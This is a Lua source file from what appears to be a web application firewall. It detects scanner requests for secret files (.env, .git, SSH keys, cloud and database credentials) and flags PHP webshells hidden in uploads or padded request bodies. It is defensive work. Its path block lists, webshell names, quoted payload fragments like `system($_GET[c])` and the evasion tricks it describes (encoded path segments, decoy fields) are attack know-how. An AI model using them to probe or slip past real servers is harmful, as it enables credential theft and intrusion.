-- already been served. Rule 201 scores /.env, /.git/ and wp-config.php too,
-- but only for a client whose User-Agent already scored (empty, a script
-- library), and scanners send a browser's: on earth (2026-12-13) it had 0
-- URI_ENV / URI_WPCONFIG hits against thousands of such requests in the
-- access log. This rule is the in-path check, on the first request.
--
-- Narrow on purpose (CLAUDE.md §6, "promote logonly -> challenge -> block"):
--   * GET, HEAD and POST only: the reads (Apache's default handler serves a
--     static file to a POST too). WebDAV verbs (PUT, MOVE, PROPFIND, ...)
--     never match.
--   * A WebDAV client reads every file it syncs with a plain GET, so a
--     WebDAV target (is_webdav_target: Nextcloud's /remote.php/, a gated
--     cPanel Web Disk host) never matches, and neither does a cPanel session
--     path (/cpsess<N>/...: File Manager's viewer reads a customer's .env or
--     wp-config.php there, on the panel ports and the proxy subdomains). A
--     docroot holds no /cpsess<N>/ directory, so that skip leaks nothing.
--   * The last path segment is matched by exact name, prefix or suffix,
--     never as a substring of the whole path (/blog/environment/ is not .env).
--   * .env templates (.env.example, .env.sample, .env.dist, .env.template)
--     are published on purpose and never match.
-- Tags: ENV, GIT, SSH_KEY, SSH_DIR, AWS, HTPASSWD, TERRAFORM, CREDENTIALS,
-- HISTORY, WPCONFIG, PHP_BACKUP, PROC_ENVIRON; since 2026-12-20 (the names a
-- GCP sweep and the malpath list ask for, read from the fleet's edge logs)
-- CRED_DOTFILE, SFTP_CONFIG, APPSETTINGS, APP_SECRETS, DOCKER,
-- DOCKER_COMPOSE, KUBE, WP_DEBUG_LOG, SQL_DUMP. Never: a single-page app's
-- runtime config (/config.json, /config.js, /env.js, /env.json,
-- /runtime-config.json, /firebase-config.json): sites on the fleet serve
-- them to their visitors' browsers (greenstrom.gr, ivessel.ai), and a
-- Firebase web config is public by design. Since 2026-12-21 BUILD_CONFIG:
-- a JavaScript project's build or process config by name
-- (SECRET_BUILD_CONFIG_STEMS), which no page ever loads.
-- Built in a closure: the main chunk is at Lua's 200-local limit, so this
-- section adds no local to it.
_M.detect_secret_file_path = (function()
  local SECRET_FILE_METHODS = { get = true, head = true, post = true }
  local SECRET_FILE_DIRS = {
    { "/.git/",             "GIT" },
    { "/.ssh/",             "SSH_DIR" },
    { "/.aws/",             "AWS" },
    { "/proc/self/environ", "PROC_ENVIRON" },
    -- 2026-12-20 (the GCP sweep): a Docker / Kubernetes client's config
    -- holds registry and cluster credentials.
    { "/.docker/",          "DOCKER" },
    { "/.kube/",            "KUBE" },
  }
  -- 2026-12-20: whole paths, matched at the end of the path.
  local SECRET_FILE_PATH_SUFFIXES = {
    -- WordPress's WP_DEBUG_LOG default: paths, queries, sometimes
    -- credentials and customers' e-mail addresses.
    { "/wp-content/debug.log", "WP_DEBUG_LOG" },
    -- An editor's SFTP plugin config, with the server's password.
    { "/.vscode/sftp.json",    "SFTP_CONFIG" },
  }
  -- 2026-12-20: database dumps by the names the sweeps ask for (no generic
  -- *.sql: a site may publish one on purpose), each also gzip / zip / tar.gz
  -- / bz2 compressed.
  local SECRET_FILE_SQL_STEMS = {
    ["database"] = true, ["dump"] = true, ["db"] = true, ["backup"] = true,
    ["mysql"] = true, ["db_backup"] = true, ["data"] = true,
    ["mysqldump"] = true, ["dbdump"] = true, ["www"] = true,
  }
  local SECRET_FILE_SQL_EXTS = { ".sql", ".sql.gz", ".sql.zip", ".sql.tar.gz", ".sql.bz2" }
  -- 2026-12-21: a JavaScript project's build or process config, .js / .cjs /
  -- .mjs / .ts / .cts / .mts. A bundler or process manager reads it from the
  -- project's directory; no page ever loads it, so a request for one is a
  -- scanner's (a 2026-12-20/21 sweep asked for all of them on every node;
  -- four days of the 7 edge nodes' logs held no 200 from a real file).
  -- ecosystem.config (pm2) carries the app's environment, next / nuxt /
  -- vite / webpack / gatsby configs often an env block, knexfile and
  -- ormconfig the database credentials. These files do sit in docroots
  -- (a WordPress plugin's webpack.config.js, a Laravel app's vite.config.js),
  -- which is why they are worth refusing. A runtime config the browser
  -- loads (/config.js, /env.js, /runtime-config.js, /aws-exports.js) is not
  -- one of them. The static-asset locations in cfm-edge.conf skip cfm.lua,
  -- so their regex leaves these names out (a .js one would never reach this
  -- rule otherwise); cfm_waf_secret_file_test.lua pins that regex to this
  -- list.
  local SECRET_BUILD_CONFIG_STEMS = {
    "ecosystem.config", "next.config", "nuxt.config", "vite.config",
    "webpack.config", "webpack.mix", "gatsby-config", "knexfile", "ormconfig",
  }
  local SECRET_BUILD_CONFIG = {}
  for i = 1, #SECRET_BUILD_CONFIG_STEMS do SECRET_BUILD_CONFIG[SECRET_BUILD_CONFIG_STEMS[i]] = true end
  local SECRET_BUILD_CONFIG_EXTS = { js = true, cjs = true, mjs = true, ts = true, cts = true, mts = true }
  _M.SECRET_BUILD_CONFIG_STEMS = SECRET_BUILD_CONFIG_STEMS  -- the edge conf's static regex (test)
  local SECRET_FILE_NAMES = {
    [".env"]             = "ENV",
    [".git"]             = "GIT",
    [".git-credentials"] = "GIT",
    [".htpasswd"]        = "HTPASSWD",
    ["id_rsa"]           = "SSH_KEY",
    ["id_dsa"]           = "SSH_KEY",
    ["id_ecdsa"]         = "SSH_KEY",
    ["id_ed25519"]       = "SSH_KEY",
    [".bash_history"]    = "HISTORY",
    [".zsh_history"]     = "HISTORY",
    [".sh_history"]      = "HISTORY",
    [".mysql_history"]   = "HISTORY",
    [".psql_history"]    = "HISTORY",
    [".python_history"]  = "HISTORY",
    -- 2026-12-20 (the GCP sweep and the malpath list): client dotfiles
    -- that hold a token or a password.
    [".npmrc"]           = "CRED_DOTFILE",
    [".pypirc"]          = "CRED_DOTFILE",
    [".netrc"]           = "CRED_DOTFILE",
    [".pgpass"]          = "CRED_DOTFILE",
    [".my.cnf"]          = "CRED_DOTFILE",
    [".s3cfg"]           = "CRED_DOTFILE",
    [".boto"]            = "CRED_DOTFILE",
    [".dockercfg"]       = "DOCKER",
    ["sftp-config.json"] = "SFTP_CONFIG",
    [".ftpconfig"]       = "SFTP_CONFIG",
    -- An ASP.NET app's settings (connection strings); a framework's
    -- secrets / database settings (Rails, Symfony).
    ["appsettings.json"] = "APPSETTINGS",
    ["secrets.yml"]      = "APP_SECRETS",
    ["secrets.yaml"]     = "APP_SECRETS",
    ["database.yml"]     = "APP_SECRETS",
    ["database.yaml"]    = "APP_SECRETS",
    ["parameters.yml"]   = "APP_SECRETS",
    ["parameters.yaml"]  = "APP_SECRETS",
  }
  local SECRET_FILE_SUFFIXES = {
    { ".tfstate",              "TERRAFORM" },
    { ".tfstate.backup",       "TERRAFORM" },
    { ".tfvars",               "TERRAFORM" },
    { ".tfvars.json",          "TERRAFORM" },
    { "credentials.json",      "CREDENTIALS" },
    { "service-account.json",  "CREDENTIALS" },
    { "service_account.json",  "CREDENTIALS" },
  }
  local SECRET_FILE_ENV_TEMPLATES = { example = true, sample = true, dist = true, template = true }
  local SECRET_FILE_PHP_LEFTOVERS = { ".php~", ".php.swp", ".php.swo", ".php.orig" }

  local function ends_with(s, suffix)
    return #s >= #suffix and s:sub(-#suffix) == suffix
  end

  -- method: lower-case; uri: the decoded path (ngx.var.uri, no query, on the
  -- web edge and the panel gate alike); host: the request's Host.
  return function(method, uri, host)
    if not SECRET_FILE_METHODS[method or ""] then return nil end
    if type(uri) ~= "string" or uri == "" then return nil end
    local p = lower(uri)
    if p:find("^/cpsess%d+/") then return nil end
    if _M.is_webdav_target(p, host) then return nil end

    for i = 1, #SECRET_FILE_DIRS do
      local d = SECRET_FILE_DIRS[i]
      if has(p, d[1]) then return d[2] end
    end
    for i = 1, #SECRET_FILE_PATH_SUFFIXES do
      local s = SECRET_FILE_PATH_SUFFIXES[i]
      if ends_with(p, s[1]) then return s[2] end
    end

    local last = p:match("^.*/(.*)$") or p
    if last == "" then return nil end

    -- An editor's `name~` copy is the same file (.env~, .htpasswd~).
    local tag = SECRET_FILE_NAMES[last] or SECRET_FILE_NAMES[last:gsub("~$", "")]
    if tag then return tag end

    -- appsettings.<environment>.json (appsettings.Production.json).
    if last:match("^appsettings%.[%w_-]+%.json$") then return "APPSETTINGS" end
    -- docker-compose.yml / .yaml and its per-environment copies
    -- (docker-compose.prod.yml): the services' environment, passwords too.
    if last:match("^docker%-compose%.ya?ml$")
       or last:match("^docker%-compose%.[%w_-]+%.ya?ml$") then
      return "DOCKER_COMPOSE"
    end
    do
      -- The bare stem too (/knexfile, /next.config): with Apache's MultiViews
      -- on, content negotiation serves knexfile.js for it.
      if SECRET_BUILD_CONFIG[last] then return "BUILD_CONFIG" end
      local stem, ext = last:match("^(.+)%.(%a+)$")
      if stem and SECRET_BUILD_CONFIG[stem] and SECRET_BUILD_CONFIG_EXTS[ext] then
        return "BUILD_CONFIG"
      end
    end
    for i = 1, #SECRET_FILE_SQL_EXTS do
      local ext = SECRET_FILE_SQL_EXTS[i]
      if ends_with(last, ext) and SECRET_FILE_SQL_STEMS[last:sub(1, #last - #ext)] then
        return "SQL_DUMP"
      end
    end

    if last:sub(1, 5) == ".env." then
      for word in last:sub(6):gmatch("[^.]+") do
        if SECRET_FILE_ENV_TEMPLATES[word] then return nil end
      end
      return "ENV"
    end

    for i = 1, #SECRET_FILE_SUFFIXES do
      local s = SECRET_FILE_SUFFIXES[i]
      if ends_with(last, s[1]) then return s[2] end
    end

    -- wp-config.php and every copy of it (.bak, .old, .txt, .php~, .php.swp);
    -- wp-config-sample.php (a hyphen) is the published template.
    if last:sub(1, 10) == "wp-config." then return "WPCONFIG" end
    if has(last, ".php.bak") or has(last, ".php.old") or has(last, ".php.save") then
      return "PHP_BACKUP"
    end
    -- An editor leftover of a PHP file is served as its source (config.php~,
    -- db.php.swp, index.php.orig): the same disclosure as a .bak copy.
    for i = 1, #SECRET_FILE_PHP_LEFTOVERS do
      if ends_with(last, SECRET_FILE_PHP_LEFTOVERS[i]) then return "PHP_BACKUP" end
    end
    return nil
  end
end)()

-- ── cfm-edge's body facts ($cfm_body_facts, ngx_cfm) ─────────────────────────
-- cfm-edge's Rust module reads every request body whole, multipart and
-- urlencoded as PHP reads them, and writes one summary line
-- ($cfm_body_facts; cfm-edge modules/cfm_body/README.md): the parts, each
-- with its name, extension, declared type, the class its bytes are, its size,
-- `~mm` (the name or type promises a format the bytes are not) and the
-- markers found in it, and `past=1` when a marker ended past the 32 KB the
-- rules here read (Limits::window = waf_body_max_len). The line is complete
-- in the access phase once the body is read (the module finishes it at the
-- body's last buffer). cfm.lua reads it and parses it here; nil = not
-- reported (an edge without ngx_cfm, `cfm_body` off, a body not read), and
-- then the rules below decide nothing. docs/edge-body-facts.md.

;(function() -- own scope: the main chunk is at LuaJIT's 200-local limit
-- One part token: `F|f:name:.ext:ct:class:size` then `+` (open), `~mm`,
-- `~av`, `!m1+m2` (markers), `!name:m1+m2` (markers in its names). Every
-- field before the size is a summary token ([A-Za-z0-9._-[]/+], `-` empty),
-- so none holds a `:`.
local function parse_bf_part(t)
  local kind, name, ext, ct, class, size, rest =
    t:match("^([Ff]):([^:]*):([^:]*):([^:]*):([^:]*):(%d+)(.*)$")
  if not kind then return nil end
  local p = {
    file = (kind == "F"), name = name, class = class, size = tonumber(size),
    ext = (ext ~= "-") and ext:sub(2) or nil,
    ct = (ct ~= "-") and ct or nil,
    hits = {}, name_hits = {}, past = {},
  }
  if rest:sub(1, 1) == "+" then p.open = true; rest = rest:sub(2) end
  if rest:sub(1, 3) == "~mm" then p.mm = true; rest = rest:sub(4) end
  if rest:sub(1, 3) == "~av" then p.av = true; rest = rest:sub(4) end
  local nh = rest:find("!name:", 1, true)
  local body_hits = nh and rest:sub(1, nh - 1) or rest
  if nh then
    for m in rest:sub(nh + 6):gmatch("[^+]+") do p.name_hits[m] = true end
  end
  if body_hits:sub(1, 1) == "!" then
    for m in body_hits:sub(2):gmatch("[^+]+") do
      -- cfm-edge from 2026-12-19 (#83): `past_<marker>` after the markers,
      -- for each that ended past the 32 KB window (the line says pm=1)
      local base = m:match("^past_(.+)$")
      if base then
        p.past[base] = true
      else
        p.hits[m] = true
        p.any_hit = true
      end
    end
  end
  return p
end

-- parse_body_facts(line) -> table or nil. nil for an empty or unreadable
-- line ("not reported", never "nothing found"). A cut line (cut=1) loses its
-- last, possibly half-written part and is marked cut.
function _M.parse_body_facts(line)
  if type(line) ~= "string" or line == "" then return nil end
  local f = { parts = {}, any_hit = false }
  local toks = {}
  for t in line:gmatch("%S+") do toks[#toks + 1] = t end
  local last_part_tok
  for i = 1, #toks do
    local t = toks[i]
    local k, v = t:match("^(%a+)=(%S*)$")
    if k and (k == "enc" or k == "bytes" or k == "n" or k == "closed" or k == "past" or k == "pm" or k == "glued"
              or k == "partial" or k == "cut" or k == "us" or k == "drop" or k == "hidden") then
      -- the token just before cut=1 may be a part cut mid-token (its size
      -- or its markers lost): never read half a part
      if k == "cut" and v == "1" and last_part_tok == i - 1 then
        f.parts[#f.parts] = nil
      end
      f[k] = v
    elseif t:match("^[Ff]:") then
      local p = parse_bf_part(t)
      if p then
        f.parts[#f.parts + 1] = p
        last_part_tok = i
      end
    end
  end
  if not f.enc then return nil end
  for i = 1, #f.parts do
    local p = f.parts[i]
    if p.any_hit or next(p.name_hits) then f.any_hit = true end
  end
  f.past = (f.past == "1")
  f.partial = (f.partial == "1")
  f.cut = (f.cut == "1")
  -- cfm-edge from 2026-12-18 (#68) fits a long line by dropping whole parts,
  -- plain ones first and the files PHP reads with evidence last: drop= the
  -- parts left out of the line, hidden= those with evidence among them (or
  -- never kept). An older cfm-edge cut the line instead (cut=1). Either way
  -- the facts are then incomplete: a part the line does not list is not
  -- "clean".
  f.drop = tonumber(f.drop) or 0
  f.hidden = tonumber(f.hidden) or 0
  f.incomplete = f.cut or f.hidden > 0
  -- pm=1 (cfm-edge #83, 2026-12-19): each listed part marks which of its
  -- markers ended past the 32 KB window (`p.past`), so a part without one
  -- has none past. Without it (an older cfm-edge) only the body-wide
  -- past=1 is known.
  f.pm = (f.pm == "1")
  -- glued=1 (cfm-edge from 2026-12-23): the body's own delimiter stands
  -- inside a file, so PHP may read other parts than the ones listed (rule
  -- 420). An older cfm-edge does not say.
  f.glued = (f.glued == "1")
  return f
end

-- The two kinds of PHP marker, for rules 418 and 419 (2026-12-16, cfm-edge's php_short and
-- sg_* markers). PHP context: the source itself is there (an opening tag, the
-- verified short tag, a webshell's name). A call: a function a shell runs,
-- which an article about PHP names too, so it counts only next to a request
-- superglobal (`system($_GET[c])`, `$f($_POST[2])` has the superglobal and
-- php_short). A bare `eval(` in a blog post is neither.
local BF_PHP_CONTEXT = {
  "php_tag", "php_tag_pct", "php_tag_json", "php_tag_json2",
  "php_echo", "php_echo_pct", "php_short",
  "ws_b374k", "ws_c99", "ws_r57", "ws_indoxploit", "ws_0byt3m1n1", "ws_weevely",
}
-- Rule 419's PHP context in a binary part: BF_PHP_CONTEXT without the short
-- tag, which compressed bytes spell by chance (`<? $`).
local BF_POLYGLOT_CONTEXT = {}
for _, m in ipairs(BF_PHP_CONTEXT) do
  if m ~= "php_short" then BF_POLYGLOT_CONTEXT[#BF_POLYGLOT_CONTEXT + 1] = m end
end
local BF_PHP_CALLS = {
  "eval", "assert", "create_func", "shell_exec", "passthru", "system",
  "proc_open", "fput_contents", "move_upload", "gzinflate", "str_rot13",
  "php_wrapper", "phar", "expect",
}
local BF_SUPERGLOBALS = {
  "sg_get", "sg_post", "sg_request", "sg_cookie", "sg_server", "sg_files", "sg_globals",
}
local function bf_first(p, list)
  for i = 1, #list do
    if p.hits[list[i]] then return list[i] end
  end
  return nil
end

-- What a web server runs, by the uploaded file's extension (cfm-edge
-- modules/cfm_body/src/magic.rs ext_group's Script).
local BF_SCRIPT_EXT = {
  php = true, php2 = true, php3 = true, php4 = true, php5 = true, php6 = true,
  php7 = true, php8 = true, phtml = true, pht = true, phps = true, phar = true,
  inc = true, shtml = true, cgi = true, pl = true, asp = true, aspx = true,
  jsp = true, jspx = true, htaccess = true,
}

-- The binary classes a PHP marker has no business in (magic.rs Class names).
local BF_BINARY_CLASS = {
  jpeg = true, png = true, gif = true, webp = true, tiff = true, ico = true,
  pdf = true, heif_mp4 = true, riff = true, mkv = true, mp3 = true, ogg = true,
  flac = true, ole = true, rtf = true,
}

-- `<?=` is three bytes, and in megabytes of binary data it turns up by
-- chance even in the form cfm-edge verifies there (followed by PHP-shaped
-- bytes): the 2026-12-17 replay of the fleet's facts found it alone in
-- WordPress media uploads (JPEG / PNG / WebP of 0.1-3 MB) and in an app's
-- own 1.5 MB binary deploy upload, never in an attack. So in a binary part
-- (an image, a PDF, audio, or bytes cfm-edge could not name, class `bin`)
-- the echo tag counts for rules 418 and 419 only next to a call or a request
-- superglobal, as a shell's has (`<?=`$_GET[c]`?>`, `<?=system($_GET[c])?>`);
-- chance bytes never spell `$_get` too. `<?php`, the verified short tag and a
-- webshell's name count alone, as before.
local BF_ECHO = { php_echo = true, php_echo_pct = true }
-- Also the executables (elf, exe), and an archive in a form FIELD, which
-- cfm-edge scans whatever its first bytes say. Not an archive sent as a file:
-- cfm-edge scans one only under a script's name or type (`shell.php.jpg` with
-- a zip's first bytes), and there every marker counts.
local BF_OTHER_BINARY = { bin = true, elf = true, exe = true }
local BF_ARCHIVE = { zip = true, gzip = true, bzip2 = true, xz = true, rar = true, ["7z"] = true }
local function bf_binary(p)
  return BF_BINARY_CLASS[p.class] or BF_OTHER_BINARY[p.class] or (not p.file and BF_ARCHIVE[p.class])
end
local function bf_first_evidence(p, list)
  local echo_ok = not bf_binary(p)
    or bf_first(p, BF_PHP_CALLS) ~= nil or bf_first(p, BF_SUPERGLOBALS) ~= nil
  for i = 1, #list do
    local m = list[i]
    if p.hits[m] and (echo_ok or not BF_ECHO[m]) then return m end
  end
  return nil
end

-- Rule 418: PHP in a body the module saw past the 32 KB the rules here read
-- (`past=1`): a part with a PHP-context marker, or a call next to a request
-- superglobal. The facts say past=1 for the body, not for one marker, so the
-- tag names the first part that qualifies: PAST_<MARKER>_FILE / _FIELD, a
-- call's tag ending _SG. A cfm-edge older than php_short / sg_* (before
-- 2026-12-16) reports neither: there a short-tag shell's only marker is its
-- call, and 418 does not see it (logonly: a gap in the measurement, never a
-- block).
--
-- Code editors (2026-12-19): a field that only an authenticated editor's
-- save reads, on that editor's path, holds PHP by design (the theme / plugin
-- file being saved, a snippet). Every 418 hit on the fleet from 2026-12-16 to
-- 12-18 was one: WordPress's file editor (`newcontent`, rigel ×2) and WPCode
-- (titan). Such a part does not count; PHP in any OTHER part of the same body
-- still does. Keyed on the path (request line) and the field's NAME, never on
-- a routing value such as admin-ajax's `action` (which can sit past the 32 KB
-- the Lua reads and is overridable in the body: docs/waf.md FP case 6). A
-- sender may name a field `newcontent`, but a vulnerable handler reads its
-- own field: WordPress core reads `newcontent` only in
-- wp_ajax_edit_theme_plugin_file (logged in, nonce, edit_themes /
-- edit_plugins), WPCode its snippet fields only in its own save. The boundary
-- is which code reads that name, as for the installer and the code editors of
-- is_known_legit_php_upload_endpoint (FP case 7); WordPress runs every
-- plugin's init / plugins_loaded, and admin-ajax its nopriv hooks, without a
-- login. Residual: a handler that writes the whole $_POST, or a field the
-- sender names, to a file (docs/waf.md "Rules 418 and 419").
--
-- Where the skip holds (independent review, 2026-12-19), every condition
-- failing closed (the part counts):
--   * the facts are complete: no hidden=, no drop=, no cut. Otherwise the
--     editor fields could be decoys that push the real shell out of the 4 KB
--     line (100+ `newcontent` fields, then `cmd=<?php system(...)`: HIDDEN,
--     which stays logonly);
--   * each editor field appears once (WordPress and WPCode send it once);
--   * the RAW request path ($request_uri before `?`) equals the editor's,
--     case and all (so no `%`, dot segment or `//`): nginx's $uri decodes and merges dot segments
--     (`/x/up.php/..%2f..%2fwp-admin/admin-ajax.php` is $uri
--     /wp-admin/admin-ajax.php while the origin may run up.php);
--   * WPCode's page= appears once, never as page[], in a query without `%`
--     (PHP keeps the last duplicate, decodes names: `pa%67e=` is page, and
--     a later page[] makes it an array).
-- The module's name token maps a byte outside [A-Za-z0-9._-[]/+] to `_`, so
-- `newcontent` (no `_`) is exactly PHP's key; a WPCode name's `_` may stand
-- for another byte (`wpcode%00snippet_code`), a key no editor or plugin reads.
local BF_PAST_EDITOR_FIELDS = {
  -- WordPress's theme / plugin file editor: the save is admin-ajax's
  -- edit-theme-plugin-file; the two screens took the POST before WP 4.9.
  ["/wp-admin/admin-ajax.php"]   = { fields = { newcontent = true } },
  ["/wp-admin/theme-editor.php"] = { fields = { newcontent = true } },
  ["/wp-admin/plugin-editor.php"] = { fields = { newcontent = true } },
  -- WPCode (Insert Headers and Footers): a snippet's save posts to its own
  -- admin screen, keyed on the query's page=.
  ["/wp-admin/admin.php"] = {
    page = "wpcode-snippet-manager",
    fields = { wpcode_snippet_code = true, wpcode_snippet_text = true },
  },
}

-- bf_editor_for(f, raw_uri, args) -> the editor entry whose fields this body's
-- 418 skips, or nil (every part counts). raw_uri is $request_uri.
local function bf_editor_for(f, raw_uri, args)
  if type(raw_uri) ~= "string" then return nil end
  if f.cut or (f.hidden or 0) ~= 0 or (f.drop or 0) ~= 0 then return nil end
  -- exact: an encoded byte, a dot segment or `//` is never an editor's path
  local e = BF_PAST_EDITOR_FIELDS[raw_uri:match("^[^?]*")]
  if not e then return nil end
  if e.page then
    local a = args or ""
    if a:find("%", 1, true) then return nil end
    local n, val = 0, nil
    for k, v in ("&" .. a):gmatch("&([^&=]*)=?([^&]*)") do
      -- page[] / page[x] make $_GET['page'] an array: never WPCode's
      if k:sub(1, 5) == "page[" then return nil end
      if k == "page" then n = n + 1; val = v end
    end
    if n ~= 1 or val ~= e.page then return nil end
  end
  local seen = {}
  for i = 1, #f.parts do
    local nm = f.parts[i].name
    if e.fields[nm] then
      if seen[nm] then return nil end
      seen[nm] = true
    end
  end
  return e
end

local bf_past_visible
-- detect_body_facts_past(f, raw_uri, args): raw_uri is the request's
-- $request_uri and args its query, for the code-editor fields above; without
-- them every part counts.
function _M.detect_body_facts_past(f, raw_uri, args)
  if not f or not f.past then return nil end
  local tag = bf_past_visible(f, bf_editor_for(f, raw_uri, args))
  if tag then return tag end
  -- A marker past 32 KB, and a part with evidence the line could not list
  -- (hidden=, cfm-edge #68): the part 418 would read is not in the facts.
  -- From #68 the files PHP reads are listed first (docs/edge-body-facts.md "A
  -- long line"), so this is mostly a PHP field or a decoy that did not fit, the
  -- shape of a body padded to hide one.
  -- Measured, logonly like 418 (2026-12-18).
  if (f.hidden or 0) > 0 then return "HIDDEN" end
  return nil
end

-- body_facts_past_enforced(tag): 418 enforces (blocks) PHP context in an
-- uploaded FILE only (2026-12-19). An older cfm-edge says past=1 for the BODY
-- (independent review): a field whose `<?php` sits in the first 32 KB, which
-- the Lua rules read and do not block (a long post save), counted once any
-- marker of the body ended past 32 KB. In a file part that early `<?php` is
-- 402's already, so a FILE tag adds no false hit of its own. cfm-edge #83
-- marks past per marker (pm=1, bf_past_context), but `past_` means SOME
-- occurrence ended past the window, so a post with a second `<?php` block
-- after 32 KB still counts: a field (`_FIELD`), a call next to a superglobal
-- (`_SG_`) and HIDDEN stay logonly whatever 418's mode, by choice, until a
-- burn-in on the per-marker facts.
function _M.body_facts_past_enforced(tag)
  if type(tag) ~= "string" or tag:sub(1, 5) ~= "PAST_" then return false end
  return tag:sub(-5) == "_FILE" and not tag:find("_SG_", 1, true)
end

-- The tag of every part with evidence; the first enforced one wins over any
-- logged-only one wherever it sits, so a decoy field (`x=eval($_GET[1])`) in
-- front of the shell cannot turn its block into a log line (review).
-- With pm=1 (cfm-edge #83) the past is per part:
--   * a FIELD counts only on what ended past the window, what the Lua rules
--     here did not read: a PHP-context marker that is itself past, or a call
--     and a superglobal of which at least one is past. A `<?php` in a long
--     post's first 32 KB with a later `system(` no longer counts.
--   * a FILE counts on any PHP context once some marker of THAT part is past
--     (no longer one in another part). Stricter would miss an opener that
--     ends just inside the window while what makes it PHP lies beyond:
--     `<?=` ending at byte 32768, then `$_GET[c]` (independent review; 402
--     and 415 need the expression, which they cannot read). A file's early
--     `<?php` is 402's block anyway.
-- Without pm=1 (an older cfm-edge) the body-wide past=1 stands for every
-- marker, as before.
local function bf_part_past(p, pm)
  return not pm or (p.file and next(p.past) ~= nil)
end

-- In a binary part (an image, a PDF, audio, `bin`, an executable) the short
-- tag never counts, as for rule 419's POLYGLOT: compressed bytes spell
-- `<? $x(` by chance. A 5 MB JPEG uploaded to a listing site was 418's
-- PAST_PHP_SHORT_FILE block on rigel minutes after 418 went to block
-- (2026-12-19 17:48). `<?=` there still needs a call or a superglobal
-- (bf_first_evidence).
local function bf_past_context(p, pm)
  local list = bf_binary(p) and BF_POLYGLOT_CONTEXT or BF_PHP_CONTEXT
  if bf_part_past(p, pm) then return bf_first_evidence(p, list) end
  if p.file then return nil end
  local echo_ok = not bf_binary(p)
    or bf_first(p, BF_PHP_CALLS) ~= nil or bf_first(p, BF_SUPERGLOBALS) ~= nil
  for i = 1, #list do
    local m = list[i]
    if p.hits[m] and p.past[m] and (echo_ok or not BF_ECHO[m]) then return m end
  end
  return nil
end

local function bf_any_past(p, list)
  for i = 1, #list do
    if p.hits[list[i]] and p.past[list[i]] then return true end
  end
  return false
end

bf_past_visible = function(f, editor)
  local first
  for i = 1, #f.parts do
    local p = f.parts[i]
    if p.any_hit and not (editor and not p.file and editor.fields[p.name]) then
      local where = p.file and "_FILE" or "_FIELD"
      local tag
      local m = bf_past_context(p, f.pm)
      if m then
        tag = "PAST_" .. m:upper() .. where
      else
        local c = bf_first(p, BF_PHP_CALLS)
        if c and bf_first(p, BF_SUPERGLOBALS)
           and (bf_part_past(p, f.pm) or bf_any_past(p, BF_PHP_CALLS) or bf_any_past(p, BF_SUPERGLOBALS)) then
          tag = "PAST_" .. c:upper() .. "_SG" .. where
        end
      end
      if tag then
        if _M.body_facts_past_enforced(tag) then return tag end
        first = first or tag
      end
    end
  end
  return first
end

-- Rule 419: an uploaded file that is not what it claims, whole (the facts
-- cover the whole file, rules 402 / 412 / 415 read what is within 32 KB):
--   DISGUISE  a script name whose bytes or declared type promise another
--             format (`shell.php` sent as image/jpeg, a JPEG named .php): `~mm`
--   POLYGLOT  a binary format (an image, a PDF, audio) carrying PHP: a PHP
--             context marker (`<?=` only next to a call or a superglobal:
--             bf_first_evidence), or a call next to a superglobal. A call
--             alone is not enough there (a PDF's JavaScript says eval().
function _M.detect_body_facts_disguise(f)
  if not f then return nil end
  for i = 1, #f.parts do
    local p = f.parts[i]
    if p.file then
      if p.mm and p.ext and BF_SCRIPT_EXT[p.ext] then return "DISGUISE" end
      -- PHP context, or a call next to a superglobal: a call alone is no
      -- evidence in a binary part (a PDF's own JavaScript says eval(, an
      -- OLE / RTF document can quote system( in its text; 2026-12-17 review).
      if BF_BINARY_CLASS[p.class] and p.any_hit
         and (bf_first_evidence(p, BF_POLYGLOT_CONTEXT)
              or (bf_first(p, BF_PHP_CALLS) and bf_first(p, BF_SUPERGLOBALS))) then
        return "POLYGLOT"
      end
    end
  end
  return nil
end

-- The body-PHP rules whose hits the facts should explain: a hit of one of
-- these on a body whose facts hold no marker at all is what a facts
-- pre-filter (skip the Lua body scan when the facts are clean) would miss.
-- cfm.lua logs those (body_facts_prefilter_miss), measurement only.
_M.BODY_FACTS_PREFILTER_RULES = {
  [402] = true, [404] = true, [412] = true, [415] = true, [416] = true,
  [417] = true, [432] = true, [433] = true, [437] = true, [438] = true,
}
end)()

return _M
